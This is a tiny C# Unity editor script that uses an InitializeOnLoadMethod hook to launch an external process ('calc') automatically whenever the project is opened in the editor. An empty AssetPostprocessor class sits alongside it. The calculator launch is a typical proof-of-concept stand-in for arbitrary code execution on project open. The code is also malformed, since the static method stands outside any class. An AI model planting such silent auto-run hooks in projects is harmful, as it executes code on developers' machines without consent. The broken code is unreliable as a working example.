using UnityEditor;
using System.Diagnostics;

[ UnityEditor . InitializeOnLoadMethod ]
static void Go() { Process . Start("calc"); }
public class P : UnityEditor.AssetPostprocessor { }
